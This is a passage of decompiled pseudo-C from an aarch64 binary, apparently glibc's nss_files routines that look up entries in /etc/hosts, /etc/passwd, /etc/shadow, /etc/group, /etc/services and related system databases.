    FUN_00429f80(lVar3);
  }
  return iVar2;
}

// ---- FUN_004a1020 @ 004a1020 ----

int FUN_004a1020(undefined8 param_1,long *param_2,long *param_3,ulong param_4,int *param_5,
                undefined4 *param_6)

{
  undefined8 uVar1;
  uint uVar2;
  bool bVar3;
  undefined *puVar4;
  bool bVar5;
  int iVar6;
  long lVar7;
  ulong uVar8;
  long lVar9;
  undefined8 *puVar10;
  long *plVar11;
  int iVar12;
  long *plVar13;
  undefined8 local_88;
  long *local_80;
  undefined4 local_78;
  int local_74;
  undefined8 *local_70;
  long local_68;
  
  local_68 = *(long *)PTR_DAT_0051fb38;
  lVar7 = FUN_004ad520("/etc/hosts",0);
  puVar4 = PTR_DAT_0051fd40;
  if (lVar7 == 0) {
    lVar7 = tpidr_el0;
    if (*(int *)(lVar7 + 0x50) == 0xb) {
      iVar6 = -2;
      *param_5 = 0xb;
      *param_6 = 2;
    }
    else {
      iVar6 = -1;
      *param_5 = *(int *)(lVar7 + 0x50);
      *param_6 = 1;
    }
  }
  else {
    bVar3 = false;
    while( true ) {
      uVar8 = -(long)param_3 & 7;
      bVar5 = param_4 < uVar8;
      param_4 = param_4 - uVar8;
      param_3 = (long *)((long)param_3 + uVar8);
      if (bVar5) {
        param_4 = 0;
      }
      local_80 = (long *)0x0;
      iVar6 = FUN_004a0000(lVar7,&local_88,param_3,param_4,param_5,param_6,0,0);
      plVar13 = local_80;
      uVar1 = local_88;
      if (iVar6 != 1) break;
      iVar6 = FUN_0043c180(param_1,local_88);
      if (iVar6 == 0) {
        uVar8 = 0;
        iVar6 = 0;
        plVar11 = plVar13;
LAB_004a1130:
        iVar12 = (int)uVar8;
        if (*plVar11 != 0) {
          lVar9 = (long)iVar6;
          do {
            lVar9 = lVar9 + 1;
            iVar12 = (int)lVar9;
          } while (plVar13[lVar9] != 0);
        }
        plVar13 = plVar13 + (iVar12 + 1);
        if (param_4 < (ulong)((long)plVar13 - (long)param_3)) {
          FUN_00460a80("buflen >= bufferend - buffer","nss_files/files-hosts.c",0x1b1,
                       "_nss_files_gethostbyname4_r");
        }
        if (local_70[1] != 0) {
          FUN_00460a80("result.h_addr_list[1] == NULL","nss_files/files-hosts.c",0x1ba,
                       "_nss_files_gethostbyname4_r");
        }
        puVar10 = (undefined8 *)*param_2;
        param_4 = param_4 - ((long)plVar13 - (long)param_3);
        if (puVar10 == (undefined8 *)0x0) {
          uVar8 = -(long)plVar13 & 7;
          if ((param_4 <= uVar8) || (param_4 - uVar8 < 0x28)) {
            iVar6 = -2;
            *param_5 = 0x22;
            *param_6 = 0xffffffff;
            FUN_00429f80(lVar7);
            goto LAB_004a123c;
          }
          puVar10 = (undefined8 *)((long)plVar13 + uVar8);
          param_4 = (param_4 - uVar8) - 0x28;
          plVar13 = puVar10 + 5;
          *param_2 = (long)puVar10;
        }
        *puVar10 = 0;
        if (bVar3) {
          uVar1 = 0;
        }
        lVar9 = *param_2;
        *(undefined8 *)(lVar9 + 8) = uVar1;
        *(undefined4 *)(lVar9 + 0x10) = local_78;
        thunk_FUN_00400290(lVar9 + 0x14,*local_70,(long)local_74);
        param_2 = (long *)*param_2;
        uVar2 = *(uint *)(puVar4 + 0x40);
        *(undefined4 *)((long)param_2 + 0x24) = 0;
        if ((uVar2 >> 4 & 1) == 0) goto LAB_004a12b8;
        bVar3 = true;
        param_3 = plVar13;
      }
      else if (*plVar13 != 0) {
        uVar8 = 1;
        do {
          iVar6 = FUN_0043c180(param_1);
          if (iVar6 == 0) {
            iVar6 = (int)uVar8;
            plVar11 = plVar13 + (uVar8 & 0xffffffff);
            goto LAB_004a1130;
          }
          plVar11 = plVar13 + uVar8;
          uVar8 = uVar8 + 1;
        } while (*plVar11 != 0);
      }
    }
    if (iVar6 != 0 || !bVar3) goto LAB_004a12bc;
    if ((*(uint *)(PTR_DAT_0051fd40 + 0x40) >> 4 & 1) == 0) {
      FUN_00460a80("(_res_hconf.flags & HCONF_FLAG_MULTI) != 0","nss_files/files-hosts.c",0x1e2,
                   "_nss_files_gethostbyname4_r");
    }
LAB_004a12b8:
    iVar6 = 1;
LAB_004a12bc:
    FUN_00429f80(lVar7);
  }
LAB_004a123c:
  if (local_68 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar6;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004a13e4 @ 004a13e4 ----

undefined8 FUN_004a13e4(char *param_1,long param_2)

{
  char cVar1;
  int iVar2;
  uint *puVar3;
  long lVar4;
  long lVar5;
  long lVar6;
  undefined8 uVar7;
  uint uVar8;
  long lVar9;
  long lVar10;
  long local_78;
  undefined8 uStack_70;
  long local_68;
  
  local_68 = *(long *)PTR_DAT_0051fb38;
  if (*param_1 != '\0') {
    puVar3 = (uint *)FUN_004ad520("/etc/netgroup",0);
    if (puVar3 != (uint *)0x0) {
      local_78 = 0;
      uStack_70 = 0;
      lVar4 = thunk_FUN_00400290(param_1);
      *(undefined8 *)(param_2 + 0x30) = *(undefined8 *)(param_2 + 0x20);
LAB_004a1464:
      do {
        uVar8 = *puVar3;
joined_r0x004a146c:
        if ((uVar8 >> 4 & 1) != 0) {
LAB_004a153c:
          uVar7 = 0;
          FUN_0043a32c(local_78);
          FUN_00429f80(puVar3);
LAB_004a1550:
          FUN_0043a32c(*(undefined8 *)(param_2 + 0x20));
          *(undefined8 *)(param_2 + 0x20) = 0;
          *(undefined8 *)(param_2 + 0x28) = 0;
          *(undefined8 *)(param_2 + 0x30) = 0;
          goto LAB_004a162c;
        }
        uVar8 = uVar8 & 0x10;
        lVar5 = FUN_0046f000(&local_78,&uStack_70,puVar3);
        lVar6 = local_78;
        if (lVar5 < 0) goto LAB_004a153c;
        if (((lVar4 < lVar5) && (iVar2 = FUN_0043c664(local_78,param_1,lVar4), iVar2 == 0)) &&
           (lVar10 = tpidr_el0,
           (*(ushort *)(*(long *)(lVar10 + 0x30) + (ulong)*(byte *)(lVar6 + lVar4) * 2) >> 0xd & 1)
           != 0)) {
          lVar6 = lVar5 * 2 - lVar4;
          if (lVar6 < 0x200) {
            lVar6 = 0x200;
          }
          lVar10 = *(long *)(param_2 + 0x20);
          lVar9 = *(long *)(param_2 + 0x30);
          *(long *)(param_2 + 0x28) = lVar6 + *(long *)(param_2 + 0x28);
          lVar6 = FUN_0043a6b0(lVar10);
          *(long *)(param_2 + 0x20) = lVar6;
          if (lVar6 == 0) {
LAB_004a1704:
            FUN_0043a32c(lVar10);
            uVar7 = 0xffffffff;
            FUN_0043a32c(local_78);
            FUN_00429f80(puVar3);
            goto LAB_004a1550;
          }
          lVar6 = lVar6 + (lVar9 - lVar10);
          *(long *)(param_2 + 0x30) = lVar6;
          thunk_FUN_00400290(lVar6,local_78 + lVar4 + 1,lVar5 - lVar4);
          *(long *)(param_2 + 0x30) = *(long *)(param_2 + 0x30) + (lVar5 - lVar4) + -1;
          if (lVar5 != 1) {
            uVar8 = 1;
            goto LAB_004a14d0;
          }
          goto LAB_004a1604;
        }
        if (1 < lVar5) goto LAB_004a14d0;
      } while( true );
    }
    lVar4 = tpidr_el0;
    uVar7 = 0xfffffffe;
    if (*(int *)(lVar4 + 0x50) == 0xb) goto LAB_004a162c;
  }
  uVar7 = 0xffffffff;
LAB_004a162c:
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return uVar7;
LAB_004a14d0:
  do {
    lVar5 = local_78 + lVar5;
    cVar1 = *(char *)(lVar5 + -1);
    while( true ) {
      if ((cVar1 != '\n') || (*(char *)(lVar5 + -2) != '\\')) {
        if (uVar8 != 0) goto LAB_004a1604;
        uVar8 = *puVar3;
        goto joined_r0x004a146c;
      }
      if (uVar8 != 0) break;
      lVar5 = FUN_0046f000(&local_78,&uStack_70,puVar3);
      if ((lVar5 < 1) || (lVar5 == 1)) goto LAB_004a1464;
      lVar5 = local_78 + lVar5;
      cVar1 = *(char *)(lVar5 + -1);
    }
    *(long *)(param_2 + 0x30) = *(long *)(param_2 + 0x30) + -2;
    lVar5 = FUN_0046f000(&local_78,&uStack_70,puVar3);
    if (lVar5 < 1) break;
    lVar6 = lVar5;
    if (lVar5 < 0x1fd) {
      lVar6 = 0x1fd;
    }
    lVar10 = *(long *)(param_2 + 0x20);
    lVar9 = *(long *)(param_2 + 0x30);
    *(long *)(param_2 + 0x28) = lVar6 + 3 + *(long *)(param_2 + 0x28);
    lVar6 = FUN_0043a6b0(lVar10);
    *(long *)(param_2 + 0x20) = lVar6;
    if (lVar6 == 0) goto LAB_004a1704;
    lVar9 = lVar9 - lVar10;
    *(long *)(param_2 + 0x30) = lVar6 + lVar9 + 1;
    *(undefined1 *)(lVar6 + lVar9) = 0x20;
    thunk_FUN_00400290(*(undefined8 *)(param_2 + 0x30),local_78,lVar5 + 1);
    *(long *)(param_2 + 0x30) = *(long *)(param_2 + 0x30) + lVar5;
  } while (lVar5 != 1);
LAB_004a1604:
  uVar7 = 1;
  *(undefined8 *)(param_2 + 0x30) = *(undefined8 *)(param_2 + 0x20);
  *(undefined4 *)(param_2 + 0x38) = 1;
  FUN_0043a32c(local_78);
  FUN_00429f80(puVar3);
  goto LAB_004a162c;
}

// ---- FUN_004a1e2c @ 004a1e2c ----

void FUN_004a1e2c(void)

{
  FUN_004ad384(4,"/etc/networks");
  return;
}

// ---- FUN_004a1e6c @ 004a1e6c ----

int FUN_004a1e6c(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  undefined8 *local_50;
  long local_48;
  
  local_48 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_50,4,"/etc/networks");
  if (iVar1 == 1) {
    iVar1 = FUN_004a1cc0(*local_50,param_1,param_2,param_3,param_4,param_5);
    FUN_004ad344(local_50);
  }
  if (local_48 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_48 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004a1f48 @ 004a1f48 ----

int FUN_004a1f48(undefined8 param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5,undefined8 param_6)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long *plVar5;
  
  lVar3 = FUN_004ad520("/etc/networks");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    iVar1 = (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  else {
    while ((iVar1 = FUN_004a1cc0(lVar3,param_2,param_3,param_4,param_5,param_6), iVar1 == 1 &&
           (iVar2 = FUN_0043c180(param_1,*param_2), iVar2 != 0))) {
      plVar5 = (long *)param_2[1];
      lVar4 = *plVar5;
      while (lVar4 != 0) {
        iVar2 = FUN_0043c180(param_1);
        if (iVar2 == 0) goto LAB_004a1ff0;
        plVar5 = plVar5 + 1;
        lVar4 = *plVar5;
      }
    }
LAB_004a1ff0:
    FUN_00429f80(lVar3);
  }
  return iVar1;
}

// ---- FUN_004a2040 @ 004a2040 ----

int FUN_004a2040(int param_1,int param_2,long param_3,undefined8 param_4,undefined8 param_5,
                undefined8 param_6,undefined8 param_7)

{
  int iVar1;
  long lVar2;
  
  lVar2 = FUN_004ad520("/etc/networks");
  if (lVar2 == 0) {
    lVar2 = tpidr_el0;
    return (*(int *)(lVar2 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_004a1cc0(lVar2,param_3,param_4,param_5,param_6,param_7);
    if (iVar1 != 1) break;
  } while (((param_2 != 0) && (*(int *)(param_3 + 0x10) != param_2)) ||
          (*(int *)(param_3 + 0x14) != param_1));
  FUN_00429f80(lVar2);
  return iVar1;
}

// ---- FUN_004a2500 @ 004a2500 ----

void FUN_004a2500(void)

{
  FUN_004ad384(5,"/etc/protocols");
  return;
}

// ---- FUN_004a2540 @ 004a2540 ----

int FUN_004a2540(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 *local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_40,5,"/etc/protocols",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_004a23a8(*local_40,param_1,param_2,param_3,param_4);
    FUN_004ad344(local_40);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_38 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004a2610 @ 004a2610 ----

int FUN_004a2610(undefined8 param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long *plVar5;
  
  lVar3 = FUN_004ad520("/etc/protocols");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    return (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  while ((iVar1 = FUN_004a23a8(lVar3,param_2,param_3,param_4,param_5), iVar1 == 1 &&
         (iVar2 = FUN_0043c380(param_1,*param_2), iVar2 != 0))) {
    plVar5 = (long *)param_2[1];
    lVar4 = *plVar5;
    while (lVar4 != 0) {
      iVar2 = FUN_0043c380(param_1);
      if (iVar2 == 0) goto LAB_004a26ac;
      plVar5 = plVar5 + 1;
      lVar4 = *plVar5;
    }
  }
LAB_004a26ac:
  FUN_00429f80(lVar3);
  return iVar1;
}

// ---- FUN_004a2710 @ 004a2710 ----

int FUN_004a2710(int param_1,long param_2,undefined8 param_3,undefined8 param_4,undefined8 param_5)

{
  int iVar1;
  long lVar2;
  
  lVar2 = FUN_004ad520("/etc/protocols");
  if (lVar2 == 0) {
    lVar2 = tpidr_el0;
    return (*(int *)(lVar2 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_004a23a8(lVar2,param_2,param_3,param_4,param_5);
    if (iVar1 != 1) break;
  } while (*(int *)(param_2 + 0x10) != param_1);
  FUN_00429f80(lVar2);
  return iVar1;
}

// ---- FUN_004a2950 @ 004a2950 ----

void FUN_004a2950(void)

{
  FUN_004ad384(6,"/etc/passwd");
  return;
}

// ---- FUN_004a29a0 @ 004a29a0 ----

int FUN_004a29a0(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 *local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_40,6,"/etc/passwd",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_004a2800(*local_40,param_1,param_2,param_3,param_4);
    FUN_004ad344(local_40);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_38 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004a2a70 @ 004a2a70 ----

int FUN_004a2a70(char *param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  int iVar2;
  long lVar3;
  
  lVar3 = FUN_004ad520("/etc/passwd");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    return (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_004a2800(lVar3,param_2,param_3,param_4,param_5);
    if (iVar1 != 1) break;
  } while (((*param_1 - 0x2bU & 0xfd) == 0) || (iVar2 = FUN_0043c380(param_1,*param_2), iVar2 != 0))
  ;
  FUN_00429f80(lVar3);
  return iVar1;
}

// ---- FUN_004a2b6c @ 004a2b6c ----

int FUN_004a2b6c(int param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  long lVar2;
  
  lVar2 = FUN_004ad520("/etc/passwd");
  if (lVar2 == 0) {
    lVar2 = tpidr_el0;
    return (*(int *)(lVar2 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_004a2800(lVar2,param_2,param_3,param_4,param_5);
    if (iVar1 != 1) break;
  } while ((*(int *)(param_2 + 2) != param_1) || ((*(char *)*param_2 - 0x2bU & 0xfd) == 0));
  FUN_00429f80(lVar2);
  return iVar1;
}

// ---- FUN_004a3070 @ 004a3070 ----

void FUN_004a3070(void)

{
  FUN_004ad384(8,"/etc/services");
  return;
}

// ---- FUN_004a30c0 @ 004a30c0 ----

int FUN_004a30c0(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 *local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_40,8,"/etc/services",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_004a2f20(*local_40,param_1,param_2,param_3,param_4);
    FUN_004ad344(local_40);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_38 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004a3190 @ 004a3190 ----

int FUN_004a3190(undefined8 param_1,long param_2,undefined8 *param_3,undefined8 param_4,
                undefined8 param_5,undefined8 param_6)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long *plVar5;
  
  lVar3 = FUN_004ad520("/etc/services");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    iVar1 = (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  else {
    while (iVar1 = FUN_004a2f20(lVar3,param_3,param_4,param_5,param_6), iVar1 == 1) {
      if ((param_2 == 0) || (iVar2 = FUN_0043c380(param_3[3],param_2), iVar2 == 0)) {
        iVar2 = FUN_0043c380(param_1,*param_3);
        if (iVar2 == 0) break;
        plVar5 = (long *)param_3[1];
        lVar4 = *plVar5;
        while (lVar4 != 0) {
          iVar2 = FUN_0043c380(param_1);
          if (iVar2 == 0) goto LAB_004a324c;
          plVar5 = plVar5 + 1;
          lVar4 = *plVar5;
        }
      }
    }
LAB_004a324c:
    FUN_00429f80(lVar3);
  }
  return iVar1;
}

// ---- FUN_004a32a0 @ 004a32a0 ----

int FUN_004a32a0(int param_1,long param_2,long param_3,undefined8 param_4,undefined8 param_5,
                undefined8 param_6)

{
  int iVar1;
  int iVar2;
  long lVar3;
  
  lVar3 = FUN_004ad520("/etc/services");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    return (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  while( true ) {
    iVar1 = FUN_004a2f20(lVar3,param_3,param_4,param_5,param_6);
    if (iVar1 != 1) break;
    if ((*(int *)(param_3 + 0x10) == param_1) &&
       ((param_2 == 0 || (iVar2 = FUN_0043c380(*(undefined8 *)(param_3 + 0x18),param_2), iVar2 == 0)
        ))) break;
  }
  FUN_00429f80(lVar3);
  return iVar1;
}

// ---- FUN_004a34f0 @ 004a34f0 ----

void FUN_004a34f0(void)

{
  FUN_004ad384(9,"/etc/gshadow");
  return;
}

// ---- FUN_004a3540 @ 004a3540 ----

int FUN_004a3540(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 *local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_40,9,"/etc/gshadow",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_004a33a0(*local_40,param_1,param_2,param_3,param_4);
    FUN_004ad344(local_40);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_38 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004a3610 @ 004a3610 ----

int FUN_004a3610(char *param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  int iVar2;
  long lVar3;
  
  lVar3 = FUN_004ad520("/etc/gshadow");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    return (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_004a33a0(lVar3,param_2,param_3,param_4,param_5);
    if (iVar1 != 1) break;
  } while (((*param_1 - 0x2bU & 0xfd) == 0) || (iVar2 = FUN_0043c380(param_1,*param_2), iVar2 != 0))
  ;
  FUN_00429f80(lVar3);
  return iVar1;
}

// ---- FUN_004a3870 @ 004a3870 ----

void FUN_004a3870(void)

{
  FUN_004ad384(10,"/etc/shadow");
  return;
}

// ---- FUN_004a38c0 @ 004a38c0 ----

int FUN_004a38c0(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 *local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_40,10,"/etc/shadow",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_004a3720(*local_40,param_1,param_2,param_3,param_4);
    FUN_004ad344(local_40);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_38 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004a3990 @ 004a3990 ----

int FUN_004a3990(char *param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  int iVar2;
  long lVar3;
  
  lVar3 = FUN_004ad520("/etc/shadow");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    return (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_004a3720(lVar3,param_2,param_3,param_4,param_5);
    if (iVar1 != 1) break;
  } while (((*param_1 - 0x2bU & 0xfd) == 0) || (iVar2 = FUN_0043c380(param_1,*param_2), iVar2 != 0))
  ;
  FUN_00429f80(lVar3);
  return iVar1;
}

// ---- FUN_004a3e60 @ 004a3e60 ----

void FUN_004a3e60(void)

{
  FUN_004ad384(7,"/etc/rpc");
  return;
}

// ---- FUN_004a3ea0 @ 004a3ea0 ----

int FUN_004a3ea0(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 *local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_40,7,"/etc/rpc",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_004a3d08(*local_40,param_1,param_2,param_3,param_4);
    FUN_004ad344(local_40);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_38 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004a3f70 @ 004a3f70 ----

int FUN_004a3f70(undefined8 param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long *plVar5;
  
  lVar3 = FUN_004ad520("/etc/rpc");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    return (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  while ((iVar1 = FUN_004a3d08(lVar3,param_2,param_3,param_4,param_5), iVar1 == 1 &&
         (iVar2 = FUN_0043c380(param_1,*param_2), iVar2 != 0))) {
    plVar5 = (long *)param_2[1];
    lVar4 = *plVar5;
    while (lVar4 != 0) {
      iVar2 = FUN_0043c380(param_1);
      if (iVar2 == 0) goto LAB_004a400c;
      plVar5 = plVar5 + 1;
      lVar4 = *plVar5;
    }
  }
LAB_004a400c:
  FUN_00429f80(lVar3);
  return iVar1;
}

// ---- FUN_004a4070 @ 004a4070 ----

int FUN_004a4070(int param_1,long param_2,undefined8 param_3,undefined8 param_4,undefined8 param_5)

{
  int iVar1;
  long lVar2;
  
  lVar2 = FUN_004ad520("/etc/rpc");
  if (lVar2 == 0) {
    lVar2 = tpidr_el0;
    return (*(int *)(lVar2 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_004a3d08(lVar2,param_2,param_3,param_4,param_5);
    if (iVar1 != 1) break;
  } while (*(int *)(param_2 + 0x10) != param_1);
  FUN_00429f80(lVar2);
  return iVar1;
}

// ---- FUN_004a4160 @ 004a4160 ----

int FUN_004a4160(undefined8 param_1,int param_2,long *param_3,long *param_4,long *param_5,
                long param_6,int *param_7)

{
  bool bVar1;
  int iVar2;
  uint *puVar3;
  long lVar4;
  ulong uVar5;
  int iVar6;
  long *plVar7;
  long local_4e8;
  undefined8 local_4c0;
  undefined8 local_4b8;
  undefined1 auStack_4b0 [16];
  int local_4a0;
  long *local_498;
  undefined1 auStack_490 [16];
  undefined1 *local_480;
  undefined8 local_478;
  undefined1 auStack_470 [880];
  undefined8 local_100;
  long local_68;
  
  local_100 = 0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  puVar3 = (uint *)FUN_004ad520("/etc/group",0);
  if (puVar3 == (uint *)0x0) {
    lVar4 = tpidr_el0;
    iVar6 = *(int *)(lVar4 + 0x50);
    *param_7 = iVar6;
    iVar6 = (iVar6 != 0xc) - 2;
LAB_004a4330:
    if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
      FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
    }
    return iVar6;
  }
  local_4c0 = 0;
  local_478 = 0x400;
  bVar1 = false;
  local_4b8 = 0;
  local_4e8 = *param_5;
  local_480 = auStack_470;
LAB_004a4200:
  FUN_004a6360(puVar3,auStack_490);
  lVar4 = FUN_0046f000(&local_4c0,&local_4b8,puVar3);
  do {
    if (lVar4 < 0) {
      iVar6 = 1;
      if ((*puVar3 >> 4 & 1) == 0) {
        lVar4 = tpidr_el0;
        bVar1 = true;
        iVar2 = *(int *)(lVar4 + 0x50);
        *param_7 = iVar2;
        iVar6 = -2;
        if (iVar2 != 0xc) {
          iVar6 = -1;
        }
      }
LAB_004a42f8:
      if (local_480 != auStack_470) {
        FUN_0043a32c();
      }
      FUN_0043a32c(local_4c0);
      FUN_00429f80(puVar3);
      if (!bVar1) {
        iVar6 = 0;
      }
      goto LAB_004a4330;
    }
    iVar2 = FUN_004ad8a0(local_4c0,auStack_4b0,local_480,local_478,param_7);
    iVar6 = local_4a0;
    if (iVar2 == -1) {
      uVar5 = FUN_00479ba0(&local_480);
      if ((uVar5 & 1) == 0) {
LAB_004a43e8:
        iVar6 = -2;
        *param_7 = 0xc;
        bVar1 = true;
        goto LAB_004a42f8;
      }
      FUN_004a65e0(puVar3,auStack_490);
      goto LAB_004a4200;
    }
    if ((iVar2 < 1) || (local_4a0 == param_2)) goto LAB_004a4200;
    lVar4 = *local_498;
    plVar7 = local_498;
    while( true ) {
      if (lVar4 == 0) goto LAB_004a4200;
      iVar2 = FUN_0043c380(lVar4,param_1);
      if (iVar2 == 0) break;
      plVar7 = plVar7 + 1;
      lVar4 = *plVar7;
    }
    lVar4 = *param_3;
    if (lVar4 == *param_4) {
      if (param_6 < 1) {
        lVar4 = lVar4 << 1;
      }
      else {
        if (lVar4 == param_6) {
          iVar6 = 1;
          goto LAB_004a42f8;
        }
        lVar4 = lVar4 * 2;
        if (lVar4 - param_6 != 0 && param_6 <= lVar4) {
          lVar4 = param_6;
        }
      }
      local_4e8 = FUN_0043a6b0(local_4e8,lVar4 << 2);
      if (local_4e8 == 0) goto LAB_004a43e8;
      *param_5 = local_4e8;
      *param_4 = lVar4;
      lVar4 = *param_3;
      iVar6 = local_4a0;
    }
    *(int *)(local_4e8 + lVar4 * 4) = iVar6;
    *param_3 = lVar4 + 1;
    bVar1 = true;
    FUN_004a6360(puVar3,auStack_490);
    lVar4 = FUN_0046f000(&local_4c0,&local_4b8,puVar3);
  } while( true );
}

// ---- FUN_004a4620 @ 004a4620 ----

void FUN_004a4620(long *param_1,long param_2,uint param_3,int param_4,undefined4 param_5)

{
  uint uVar1;
  uint *puVar2;
  long *plVar3;
  int iVar4;
  ushort uVar5;
  int *piVar6;
  int *piVar7;
  undefined *puVar8;
  undefined *puVar9;
  undefined *puVar10;
  undefined1 *puVar11;
  undefined1 *puVar13;
  undefined8 *puVar14;
  int iVar15;
  int iVar16;
  ulong uVar17;
  undefined8 *puVar18;
  long lVar19;
  char *pcVar20;
  long *plVar21;
  undefined8 uVar22;
  long lVar23;
  long *plVar24;
  long lVar25;
  int *piVar26;
  int *piVar27;
  uint *puVar28;
  char *pcVar29;
  undefined8 uVar30;
  undefined4 *puVar31;
  long lVar32;
  uint *puVar33;
  int *piVar34;
  ulong *puVar35;
  ulong uVar36;
  ulong uVar37;
  ulong uVar38;
  long *plVar39;
  uint uVar40;
  undefined1 *puVar41;
  uint uVar42;
  ulong uVar43;
  undefined1 auStack_530 [16];
  int *local_498;
  int *local_488;
  int *local_470;
  long local_460;
  undefined1 auStack_450 [8];
  long local_448;
  long *local_438;
  int local_430;
  undefined4 local_42c;
  long local_428;
  char *local_420;
  long local_418;
  undefined1 *local_410;
  undefined8 local_408;
  undefined1 local_400 [1024];
  undefined1 *puVar12;
  
  puVar11 = auStack_530;
  uVar17 = (ulong)(param_3 + 2) * 0x18 + 0xf;
  puVar12 = auStack_530;
  puVar13 = auStack_530;
  while (puVar12 != auStack_530 + -(uVar17 & 0x3fffff0000)) {
    puVar11 = puVar13 + -0x10000;
    *(undefined8 *)(puVar13 + -0xfc00) = 0;
    puVar12 = puVar13 + -0x10000;
    puVar13 = puVar13 + -0x10000;
  }
  uVar17 = uVar17 & 0xfff0;
  lVar25 = -uVar17;
  puVar14 = (undefined8 *)(puVar11 + lVar25);
